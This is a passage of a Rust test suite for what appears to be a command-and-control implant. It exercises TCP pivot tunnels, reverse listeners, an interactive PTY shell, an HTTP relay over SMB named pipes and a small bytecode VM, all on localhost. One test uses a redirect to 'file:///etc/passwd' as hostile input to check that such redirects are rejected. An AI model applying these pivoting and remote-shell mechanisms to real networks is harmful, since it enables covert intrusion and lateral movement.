        let (line, headers, body) = read_http_req(&mut sock).await;
        sock.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            .await
            .unwrap();
        (line, headers, body)
    });
    let hub = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let hub_addr = hub.local_addr().unwrap();
    let location = format!("http://{storage_addr}/bucket/key?X-Amz-Signature=test");
    let hub_task = tokio::spawn(async move {
        let (mut sock, _) = hub.accept().await.unwrap();
        let (line, headers, body) = read_http_req(&mut sock).await;
        let resp = format!(
            "HTTP/1.1 307 Temporary Redirect\r\nLocation: {location}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
        (line, headers, body)
    });
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-redirect", payload.clone()));
    let _ = o.collect();
    let id = o.order[0].id.clone();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        oob_endpoint: format!("http://{hub_addr}/oob/tid"),
        oob_token: "oob-token".into(),
        oob_chunk_size: 60000,
        oob_chunk_count: 1,
        oob_transfer_id: "tid".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    let http = reqwest::Client::builder()
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();
    o.upload_oob(&http).await;
    assert!(
        o.order[0].oob_uploaded && !o.order[0].oob_disabled,
        "upload error: {}",
        o.order[0].last_error
    );
    let (hub_line, hub_headers, hub_body) = hub_task.await.unwrap();
    assert_eq!(hub_line, "PUT /oob/tid/0 HTTP/1.1");
    assert_eq!(header_val(&hub_headers, "authorization"), Some("Bearer oob-token"));
    assert!(!hub_body.is_empty());
    let (st_line, st_headers, st_body) = storage_task.await.unwrap();
    assert_eq!(st_line, "PUT /bucket/key?X-Amz-Signature=test HTTP/1.1");
    assert_eq!(header_val(&st_headers, "authorization"), None, "bearer token leaked across redirect");
    let opened = crate::blobout::open_oob_chunk(&o.order[0].oob_key, "tid", 0, &st_body).expect("decrypt redirected body");
    assert_eq!(opened, payload);

    // Redirects to non-http(s) schemes are rejected and disable OOB.
    let bad = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let bad_addr = bad.local_addr().unwrap();
    let bad_task = tokio::spawn(async move {
        let (mut sock, _) = bad.accept().await.unwrap();
        let _ = read_http_req(&mut sock).await;
        sock.write_all(
            b"HTTP/1.1 302 Found\r\nLocation: file:///etc/passwd\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
        )
        .await
        .unwrap();
    });
    let mut o2 = test_blob_outbox();
    o2.enqueue(blob_result("task-bad-scheme", blob_payload(500)));
    let _ = o2.collect();
    let id2 = o2.order[0].id.clone();
    o2.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2,
        chunk_size: 1024,
        total_chunks: 1,
        state: "INIT".into(),
        oob_endpoint: format!("http://{bad_addr}/oob/x"),
        oob_token: "t".into(),
        oob_chunk_size: 65536,
        oob_chunk_count: 1,
        oob_transfer_id: "x".into(),
        ..Default::default()
    }));
    let _ = o2.collect();
    o2.upload_oob(&http).await;
    bad_task.await.unwrap();
    assert!(o2.order[0].oob_disabled && !o2.order[0].oob_active);
    assert!(
        o2.order[0].last_error.contains("unsupported redirect scheme"),
        "err={}",
        o2.order[0].last_error
    );
}

// ---------------------------------------------------------------------------
// Phase 3 batch 2: Pivot / Relay / PTY / named-pipe P2P
// ---------------------------------------------------------------------------

/// Tests that touch the process-global P2P/relay manager must not interleave
/// their listener start/close sequences.
static P2P_GLOBAL_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

fn pivot_frame(stream_id: u32, body: pb::pivot_message::Body, seq: u64) -> pb::Frame {
    let payload = pb::PivotMessage { body: Some(body) }.encode_to_vec();
    let header = pb::FrameHeader {
        version: 1,
        r#type: pb::FrameType::Pivot as i32,
        priority: pb::FramePriority::Pivot as i32,
        stream_id: stream_id as u64,
        sequence: seq,
        task_id: String::new(),
        trace: None,
        payload_size: payload.len() as u32,
        flags: 0,
    };
    pb::Frame { header: Some(header), payload }
}

fn relay_frame(body: pb::relay_message::Body, seq: u64) -> pb::Frame {
    let payload = pb::RelayMessage { body: Some(body) }.encode_to_vec();
    let header = pb::FrameHeader {
        version: 1,
        r#type: pb::FrameType::Relay as i32,
        priority: pb::FramePriority::Pivot as i32,
        stream_id: 1,
        sequence: seq,
        task_id: String::new(),
        trace: None,
        payload_size: payload.len() as u32,
        flags: 0,
    };
    pb::Frame { header: Some(header), payload }
}

fn decode_pivot_frames(frames: &[pb::Frame]) -> Vec<(u32, pb::pivot_message::Body)> {
    let mut out = Vec::new();
    for f in frames {
        let Some(h) = f.header.as_ref() else { continue };
        if h.r#type != pb::FrameType::Pivot as i32 {
            continue;
        }
        let Ok(msg) = pb::PivotMessage::decode(f.payload.as_slice()) else { continue };
        if let Some(body) = msg.body {
            out.push((h.stream_id as u32, body));
        }
    }
    out
}

fn decode_relay_frames(frames: &[pb::Frame]) -> Vec<pb::relay_message::Body> {
    let mut out = Vec::new();
    for f in frames {
        let Some(h) = f.header.as_ref() else { continue };
        if h.r#type != pb::FrameType::Relay as i32 {
            continue;
        }
        let Ok(msg) = pb::RelayMessage::decode(f.payload.as_slice()) else { continue };
        if let Some(body) = msg.body {
            out.push(body);
        }
    }
    out
}

#[cfg(not(feature = "ghost"))]
async fn collect_pivot_until<F>(
    mgr: &std::sync::Arc<crate::pivot::PivotManager>,
    seen: &mut Vec<(u32, pb::pivot_message::Body)>,
    timeout_ms: u64,
    mut done: F,
) -> bool
where
    F: FnMut(&[(u32, pb::pivot_message::Body)]) -> bool,
{
    let deadline = tokio::time::Instant::now() + std::time::Duration::from_millis(timeout_ms);
    loop {
        let frames = mgr.drain_outbound(64, 1 << 20);
        seen.extend(decode_pivot_frames(&frames));
        if done(seen) {
            return true;
        }
        if tokio::time::Instant::now() >= deadline {
            return false;
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
}

async fn spawn_echo_server() -> (u16, tokio::task::JoinHandle<()>) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let ln = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = ln.local_addr().unwrap().port();
    let handle = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = ln.accept().await else { return };
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                loop {
                    match s.read(&mut buf).await {
                        Ok(0) | Err(_) => return,
                        Ok(n) => {
                            if s.write_all(&buf[..n]).await.is_err() {
                                return;
                            }
                        }
                    }
                }
            });
        }
    });
    (port, handle)
}

#[cfg(not(feature = "ghost"))]
#[tokio::test]
async fn pivot_tcp_stream_round_trip_credit_and_close() {
    use std::sync::Arc;
    use std::time::Duration;
    let (port, _echo) = spawn_echo_server().await;
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    let open = pb::PivotOpen {
        protocol: "tcp".into(),
        host: "127.0.0.1".into(),
        port: port as u32,
        ..Default::default()
    };
    mgr.handle_frame(pivot_frame(1, pb::pivot_message::Body::Open(open), 1));
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 1
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if r.ok))).await,
        "no open result"
    );
    assert_eq!(mgr.active(), 1);

    // Data flows to the target and echoes back; the writer returns credit once
    // the target socket write succeeds.
    mgr.handle_frame(pivot_frame(
        1,
        pb::pivot_message::Body::Data(pb::PivotData { data: b"hello-pivot".to_vec() }),
        2,
    ));
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 1
            && matches!(b, pb::pivot_message::Body::Data(d) if d.data == b"hello-pivot"))).await,
        "no echoed data"
    );
    assert!(seen.iter().any(|(id, b)| *id == 1
        && matches!(b, pb::pivot_message::Body::Credit(c) if c.credit_bytes == 11)));

    // Half-close flushes the writer, the echo peer sees EOF, and the reader
    // reports a half-close close frame before tearing the stream down.
    mgr.handle_frame(pivot_frame(
        1,
        pb::pivot_message::Body::Close(pb::PivotClose { half_close: true, is_reset: false }),
        3,
    ));
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 1
            && matches!(b, pb::pivot_message::Body::Close(_)))).await,
        "no close frame"
    );
    let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
    while mgr.active() != 0 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 0);

    // Opening a closed port returns ok=false with an error message.
    let closed_port = {
        let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        l.local_addr().unwrap().port()
    };
    mgr.handle_frame(pivot_frame(
        2,
        pb::pivot_message::Body::Open(pb::PivotOpen {
            protocol: "tcp".into(),
            host: "127.0.0.1".into(),
            port: closed_port as u32,
            ..Default::default()
        }),
        4,
    ));
    let mut seen2 = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen2, 5000, |s| s.iter().any(|(id, b)| *id == 2
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if !r.ok && !r.error.is_empty()))).await,
        "no failure open result"
    );
    // Frames for unknown streams are ignored.
    mgr.handle_frame(pivot_frame(
        99,
        pb::pivot_message::Body::Credit(pb::PivotCredit { credit_bytes: 10 }),
        5,
    ));
    mgr.handle_frame(pivot_frame(
        99,
        pb::pivot_message::Body::Data(pb::PivotData { data: b"x".to_vec() }),
        6,
    ));
    mgr.handle_frame(pivot_frame(
        99,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: true, half_close: false }),
        7,
    ));
    assert!(!mgr.pending());
    mgr.close_all();
}

#[cfg(not(feature = "ghost"))]
#[tokio::test]
async fn pivot_reverse_listener_accepts_inbound_stream() {
    use std::sync::Arc;
    use std::time::Duration;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    // Pick a port outside the ephemeral range so parallel tests binding :0
    // cannot steal it between the probe drop and the async listener bind.
    let mut port = 0u16;
    for candidate in 20000u16..30000 {
        if let Ok(probe) = std::net::TcpListener::bind(("127.0.0.1", candidate)) {
            port = candidate;
            drop(probe);
            break;
        }
    }
    assert_ne!(port, 0, "no free reverse-listener test port");
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    mgr.handle_frame(pivot_frame(
        7,
        pb::pivot_message::Body::Open(pb::PivotOpen {
            protocol: "reverse".into(),
            host: "127.0.0.1".into(),
            port: port as u32,
            ..Default::default()
        }),
        1,
    ));
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 7
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if r.ok))).await,
        "no reverse listener open result"
    );

    // An inbound connection to the target-side listener opens an even
    // implant-initiated stream referencing the listener control stream.
    let mut client = tokio::net::TcpStream::connect(("127.0.0.1", port as u16)).await.unwrap();
    let mut accepted_id = 0u32;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < deadline && accepted_id == 0 {
        for (id, body) in decode_pivot_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if let pb::pivot_message::Body::OpenResult(r) = &body {
                if r.ok && r.parent_stream_id == 7 {
                    assert_eq!(id % 2, 0, "reverse stream ids must be even");
                    assert!(!r.peer.is_empty());
                    accepted_id = id;
                }
            }
        }
        if accepted_id == 0 {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    }
    assert_ne!(accepted_id, 0, "no reverse stream opened");

    mgr.handle_frame(pivot_frame(
        accepted_id,
        pb::pivot_message::Body::Data(pb::PivotData { data: b"inbound".to_vec() }),
        10,
    ));
    let mut buf = vec![0u8; 7];
    tokio::time::timeout(Duration::from_secs(3), client.read_exact(&mut buf))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(&buf, b"inbound");
    client.write_all(b"reply").await.unwrap();
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == accepted_id
            && matches!(b, pb::pivot_message::Body::Data(d) if d.data == b"reply"))).await,
        "no reverse data out"
    );

    // Resetting the accepted stream removes it; closing the listener control
    // stream removes the listener itself.
    mgr.handle_frame(pivot_frame(
        accepted_id,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: true, half_close: false }),
        11,
    ));
    let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
    while mgr.active() > 1 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 1);
    mgr.handle_frame(pivot_frame(
        7,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: false, half_close: false }),
        12,
    ));
    let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
    while mgr.active() != 0 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 0);
    tokio::time::sleep(Duration::from_millis(150)).await;
    assert!(tokio::net::TcpStream::connect(("127.0.0.1", port as u16)).await.is_err());
    mgr.close_all();
}

#[test]
fn config_pipe_endpoint_transport_and_target_host() {
    let raw = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "pipe://cs-lab",
        "implant_uuid": "imp-1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    let eps = cfg.endpoint_states();
    assert_eq!(eps.len(), 1);
    assert_eq!(eps[0].transport, "pipe");
    assert_eq!(cfg.target_host().as_deref(), Some("pipe.local"));
    let raw2 = serde_json::json!({
        "server_url": "\\\\.\\pipe\\cs-lab",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg2: ImplantConfig = serde_json::from_value(raw2).unwrap();
    assert_eq!(cfg2.endpoint_states()[0].transport, "pipe");
    assert_eq!(crate::pipe::normalize_pipe_path("cs-lab").unwrap(), "\\\\.\\pipe\\cs-lab");
    assert_eq!(crate::pipe::normalize_pipe_path("\\\\.\\PIPE\\cs-lab").unwrap(), "\\\\.\\PIPE\\cs-lab");
    assert!(crate::pipe::normalize_pipe_path("  ").is_err());
}

#[cfg(all(not(feature = "ghost"), any(windows, target_os = "linux")))]
#[tokio::test]
async fn pivot_pty_stream_shell_round_trip_and_resize() {
    use std::sync::Arc;
    use std::time::Duration;
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    let open = pb::PivotOpen {
        protocol: "pty".into(),
        cols: 80,
        rows: 24,
        term: "xterm-256color".into(),
        ..Default::default()
    };
    mgr.handle_frame(pivot_frame(3, pb::pivot_message::Body::Open(open), 1));
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 5000, |s| s.iter().any(|(id, b)| *id == 3
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if r.ok && r.pid > 0 && !r.shell.is_empty()))).await,
        "pty open failed"
    );
    assert_eq!(mgr.pty_active(), 1);
    let cmd: &[u8] = if cfg!(windows) {
        b"echo pty-hello-rs\r\n"
    } else {
        b"echo pty-hello-rs\n"
    };
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::Data(pb::PivotData { data: cmd.to_vec() }),
        2,
    ));
    let mut out_bytes: Vec<u8> = Vec::new();
    let mut found = false;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
    while tokio::time::Instant::now() < deadline {
        for (id, body) in decode_pivot_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if id == 3 {
                if let pb::pivot_message::Body::Data(d) = body {
                    out_bytes.extend_from_slice(&d.data);
                }
            }
        }
        if String::from_utf8_lossy(&out_bytes).contains("pty-hello-rs") {
            found = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(found, "pty output did not contain marker; got {} bytes", out_bytes.len());
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::PtyResize(pb::PivotPtyResize { cols: 120, rows: 40 }),
        3,
    ));
    tokio::time::sleep(Duration::from_millis(50)).await;
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: true, half_close: false }),
        4,
    ));
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while mgr.active() != 0 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 0);
    assert_eq!(mgr.pty_active(), 0);
}

#[cfg(all(not(feature = "ghost"), not(any(windows, target_os = "linux"))))]
#[tokio::test]
async fn pivot_pty_stream_unsupported_platform_reports_error() {
    use std::sync::Arc;
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::Open(pb::PivotOpen { protocol: "pty".into(), ..Default::default() }),
        1,
    ));
    let mut seen = Vec::new();
    assert!(collect_pivot_until(&mgr, &mut seen, 2000, |s| s.iter().any(|(id, b)| *id == 3
        && matches!(b, pb::pivot_message::Body::OpenResult(r) if !r.ok))).await);
}

#[cfg(not(feature = "ghost"))]
#[tokio::test]
async fn relay_manager_tcp_round_trip_and_limits() {
    use std::sync::Arc;
    use std::time::Duration;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mgr = Arc::new(crate::relay::RelayManager::new());
    assert!(mgr.start_tcp("bad-address").is_err());
    let addr = mgr.start_tcp("127.0.0.1:0").unwrap();
    assert!(mgr.start_tcp("127.0.0.1:0").is_err(), "duplicate listener key must be rejected");

    let mut client = tokio::net::TcpStream::connect(&addr).await.unwrap();
    let req_body = b"sealed-poll-body";
    let req = format!(
        "POST /v1/poll?x=1 HTTP/1.1\r\nHost: pipe.local\r\nContent-Type: application/x-protobuf\r\nX-CS-Transport: tid-42\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        req_body.len()
    );
    client.write_all(req.as_bytes()).await.unwrap();
    client.write_all(req_body).await.unwrap();

    // The relay handler turns the local HTTP request into a RELAY frame.
    let mut req_msg = None;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < deadline {
        for b in decode_relay_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if let pb::relay_message::Body::Request(r) = b {
                req_msg = Some(r);
                break;
            }
        }
        if req_msg.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let req_msg = req_msg.expect("no relay request frame");
    assert_eq!(req_msg.method, "POST");
    assert_eq!(req_msg.path, "/v1/poll?x=1");
    assert_eq!(req_msg.headers.get("X-CS-Transport").map(|s| s.as_str()), Some("tid-42"));
    assert_eq!(req_msg.headers.get("Host").map(|s| s.as_str()), Some("pipe.local"));
    assert_eq!(req_msg.body, req_body);

    let mut resp_headers = std::collections::HashMap::new();
    resp_headers.insert("Content-Type".to_string(), "application/json".to_string());
    mgr.handle_frame(relay_frame(
        pb::relay_message::Body::Response(pb::RelayHttpResponse {
            request_id: req_msg.request_id,
            status_code: 200,
            headers: resp_headers,
            body: b"{\"ok\":true}".to_vec(),
            error: String::new(),
        }),
        2,
    ));
    let mut raw = Vec::new();
    tokio::time::timeout(Duration::from_secs(3), client.read_to_end(&mut raw))
        .await
        .unwrap()
        .unwrap();
    let text = String::from_utf8_lossy(&raw).to_string();
    assert!(text.starts_with("HTTP/1.1 200 OK\r\n"), "response={text}");
    assert!(text.to_ascii_lowercase().contains("content-type: application/json"), "response={text}");
    assert!(text.ends_with("{\"ok\":true}"), "response={text}");
    assert!(!mgr.busy());

    // An oversized body is rejected with 413 without emitting a RELAY frame.
    let mut big = tokio::net::TcpStream::connect(&addr).await.unwrap();
    big.write_all(b"POST /v1/poll HTTP/1.1\r\nHost: x\r\nContent-Length: 2097153\r\n\r\n")
        .await
        .unwrap();
    let mut raw = Vec::new();
    tokio::time::timeout(Duration::from_secs(3), big.read_to_end(&mut raw))
        .await
        .unwrap()
        .unwrap();
    let text = String::from_utf8_lossy(&raw);
    assert!(text.contains("413") && text.contains("relay body too large"), "response={text}");

    // close_all tears down listeners and fails pending roundtrips with 503.
    let mut pending_client = tokio::net::TcpStream::connect(&addr).await.unwrap();
    pending_client
        .write_all(b"GET /v1/ws HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    let mut queued = false;
    while tokio::time::Instant::now() < deadline && !queued {
        for b in decode_relay_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if let pb::relay_message::Body::Request(r) = b {
                if r.path == "/v1/ws" {
                    queued = true;
                }
            }
        }
        if !queued {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    }
    assert!(queued, "pending relay request was not emitted");
    mgr.close_all();
    let mut raw = Vec::new();
    tokio::time::timeout(Duration::from_secs(3), pending_client.read_to_end(&mut raw))
        .await
        .unwrap()
        .unwrap();
    let text = String::from_utf8_lossy(&raw);
    assert!(text.contains("503"), "response={text}");
    tokio::time::sleep(Duration::from_millis(150)).await;
    assert!(tokio::net::TcpStream::connect(&addr).await.is_err());
}

#[cfg(not(feature = "ghost"))]
#[tokio::test]
async fn p2p_listen_capability_tcp_forward_and_validation() {
    let _guard = P2P_GLOBAL_TEST_LOCK.lock().unwrap();
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let (port, _echo) = spawn_echo_server().await;
    let target = format!("127.0.0.1:{port}");
    let params = serde_json::json!({
        "listen": "127.0.0.1:0",
        "target": target,
        "transport": "tcp"
    })
    .to_string();
    let res = crate::capability::execute("linux.p2p_listen", params.as_bytes())
        .await
        .expect("p2p listen");
    assert_eq!(res.payload_type, "cyberstrike.v1.P2PListenResult");
    let out = pb::P2pListenResult::decode(res.payload.as_slice()).unwrap();
    assert!(!out.listen_addr.is_empty());
    assert_eq!(out.target, target);
    let mut client = tokio::net::TcpStream::connect(&out.listen_addr).await.unwrap();
    client.write_all(b"p2p-hello").await.unwrap();
    let mut buf = [0u8; 9];
    tokio::time::timeout(std::time::Duration::from_secs(3), client.read_exact(&mut buf))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(&buf, b"p2p-hello");
    drop(client);

    let err = crate::capability::execute("linux.p2p_listen", b"{}").await.err().expect("missing listen");
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = crate::capability::execute("linux.p2p_listen", br#"{"listen":"127.0.0.1:0","transport":"tcp"}"#)
        .await
        .err()
        .expect("missing target");
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = crate::capability::execute(
        "linux.p2p_listen",
        br#"{"listen":"127.0.0.1:0","target":"127.0.0.1:1","transport":"bogus"}"#,
    )
    .await
    .err()
    .expect("bad transport");
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = crate::capability::execute("linux.p2p_listen", br#"{"listen":"bad-addr","target":"127.0.0.1:1"}"#)
        .await
        .err()
        .expect("bad listen");
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);

    // transport=relay starts the global L3 RELAY listener and returns l3-relay.
    let res = crate::capability::execute("linux.p2p_listen", br#"{"listen":"127.0.0.1:0","transport":"relay"}"#)
        .await
        .expect("relay listen");
    let out = pb::P2pListenResult::decode(res.payload.as_slice()).unwrap();
    assert_eq!(out.target, "l3-relay");
    assert!(!out.listen_addr.is_empty());
    let err = crate::capability::execute("linux.p2p_listen", br#"{"listen":"127.0.0.1:0","transport":"relay"}"#)
        .await
        .err()
        .expect("duplicate relay listen");
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);
    crate::relay::global().close_all();
}

#[cfg(windows)]
#[cfg(not(feature = "ghost"))]
#[tokio::test]
async fn p2p_listen_pipe_relay_round_trip() {
    let _guard = P2P_GLOBAL_TEST_LOCK.lock().unwrap();
    let name = format!("cs-rs-test-pipe-{}", std::process::id());
    let params = serde_json::json!({"listen": name, "transport": "pipe"}).to_string();
    let res = crate::capability::execute("linux.p2p_listen", params.as_bytes())
        .await
        .expect("pipe listen");
    let out = pb::P2pListenResult::decode(res.payload.as_slice()).unwrap();
    assert_eq!(out.target, "smb-named-pipe");
    assert_eq!(out.listen_addr, format!("\\\\.\\pipe\\{name}"));
    let mgr = crate::relay::global().clone();
    let responder = tokio::spawn(async move {
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
        loop {
            for b in decode_relay_frames(&mgr.drain_outbound(64, 1 << 20)) {
                if let pb::relay_message::Body::Request(req) = b {
                    assert_eq!(req.method, "POST");
                    assert_eq!(req.path, "/v1/poll");
                    assert_eq!(req.body, b"sealed-body");
                    let mut headers = std::collections::HashMap::new();
                    headers.insert("X-Test".to_string(), "1".to_string());
                    mgr.handle_frame(relay_frame(
                        pb::relay_message::Body::Response(pb::RelayHttpResponse {
                            request_id: req.request_id,
                            status_code: 200,
                            headers,
                            body: b"pipe-reply".to_vec(),
                            error: String::new(),
                        }),
                        9,
                    ));
                    return;
                }
            }
            if tokio::time::Instant::now() >= deadline {
                panic!("no relay request over pipe");
            }
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
        }
    });
    let name2 = name.clone();
    let (data, status) = tokio::task::spawn_blocking(move || {
        crate::pipe::pipe_http_exchange(&name2, "/v1/poll", b"sealed-body", Some("tid-7"))
    })
    .await
    .unwrap()
    .expect("pipe exchange");
    assert_eq!(status, 200);
    assert_eq!(data, b"pipe-reply");
    responder.await.unwrap();
    crate::relay::global().close_all();
}

// ---------------------------------------------------------------------------
// Phase 3 batch 3: pure-data bytecode VM (CSVM v1) and linux.bytecode
// ---------------------------------------------------------------------------

fn bc_prog(
    constants: Vec<crate::bytecode::Constant>,
    code: Vec<u8>,
    max_steps: u32,
    max_stack: u16,
    locals: u8,
) -> Vec<u8> {
    crate::bytecode::Program { version: 1, flags: 0, max_steps, max_stack, num_locals: locals, constants, code }
        .encode()
        .expect("encode bytecode")
}

/// Builds module bytes without running validation, to exercise decoder checks.
fn bc_raw(
    constants: &[crate::bytecode::Constant],
    code: &[u8],
    max_steps: u32,
    max_stack: u16,
    locals: u8,
) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(b"CSVM");
    out.push(1);
    out.push(0);
    out.extend_from_slice(&max_steps.to_le_bytes());
    out.extend_from_slice(&max_stack.to_le_bytes());
    out.push(locals);
    out.extend_from_slice(&(constants.len() as u16).to_le_bytes());
    out.extend_from_slice(&(code.len() as u32).to_le_bytes());
    for c in constants {
        match c {
            crate::bytecode::Constant::Null => out.push(0),
            crate::bytecode::Constant::Bool(b) => {
                out.push(1);
                out.push(if *b { 1 } else { 0 });
            }
            crate::bytecode::Constant::Num(v) => {
                out.push(2);
                out.extend_from_slice(&v.to_le_bytes());
            }
            crate::bytecode::Constant::Str(s) => {
                out.push(3);
                out.extend_from_slice(&(s.len() as u32).to_le_bytes());
                out.extend_from_slice(s.as_bytes());
            }
        }
    }
    out.extend_from_slice(code);
    out
}

fn bc_run(
    encoded: &[u8],
    params: serde_json::Value,
    max_steps: u32,
) -> Result<crate::bytecode::RunResult, String> {
    let v = crate::bytecode::VmValue::from_json(&params);
    crate::bytecode::run(encoded, v, max_steps)
}

#[test]
fn bytecode_vm_arithmetic_params_and_round_trip() {
    use crate::bytecode::*;
    // (x + 2) * 3
    let code = vec![
        OP_LOAD_PARAM, 0, 0, OP_PUSH_CONST, 1, 0, OP_ADD, OP_PUSH_CONST, 2, 0, OP_MUL, OP_RETURN,
    ];
    let enc = bc_prog(
        vec![Constant::Str("x".into()), Constant::Num(2.0), Constant::Num(3.0)],
        code,
        200_000,
        16,
        0,
    );
    let prog = Program::decode(&enc).expect("decode");
    assert!(prog.validate().is_ok());
    assert_eq!(prog.encoded_len(), enc.len());
    assert_eq!(prog.encode().unwrap(), enc);
    let res = bc_run(&enc, serde_json::json!({"x": 3}), 0).expect("run");
    assert_eq!(res.value, VmValue::Num(15.0));
    assert_eq!(res.steps, 6);
    assert_eq!(res.max_steps, 200_000);
    assert_eq!(res.module_bytes, enc.len());
    // max_steps override can only lower the budget.
    let low = bc_run(&enc, serde_json::json!({"x": 3}), 3).expect_err("step limit");
    assert!(low.contains("step limit"), "err={low}");
    let same = bc_run(&enc, serde_json::json!({"x": 3}), 999_999).expect("override cannot raise");
    assert_eq!(same.max_steps, 200_000);
    // Falling off the end without RETURN yields null.
    let falloff = bc_prog(
        vec![Constant::Num(1.0)],
        vec![OP_PUSH_CONST, 0, 0, OP_POP],
        100,
        4,
        0,
    );
    let res = bc_run(&falloff, serde_json::json!({}), 0).expect("falloff");
    assert_eq!(res.value, VmValue::Null);
    // max_steps override above the hard limit is rejected.
    assert!(run(&enc, VmValue::Num(3.0), 1_000_001).is_err());
}

#[test]
fn bytecode_vm_control_flow_and_equality() {
    use crate::bytecode::*;
    // if x > 10 { "big" } else { "small" }
    let code = vec![
        OP_LOAD_PARAM, 0, 0, // 0
        OP_PUSH_CONST, 1, 0, // 3
        OP_GT,               // 6
        OP_JZ, 16, 0,        // 7
        OP_PUSH_CONST, 2, 0, // 10
        OP_JMP, 19, 0,       // 13
        OP_PUSH_CONST, 3, 0, // 16
        OP_RETURN,           // 19
    ];
    let enc = bc_prog(
        vec![
            Constant::Str("x".into()),
            Constant::Num(10.0),
            Constant::Str("big".into()),
            Constant::Str("small".into()),
        ],
        code,
        1000,
        8,
        0,
    );
    let big = bc_run(&enc, serde_json::json!({"x": 11}), 0).unwrap();
    assert_eq!(big.value, VmValue::Str("big".into()));
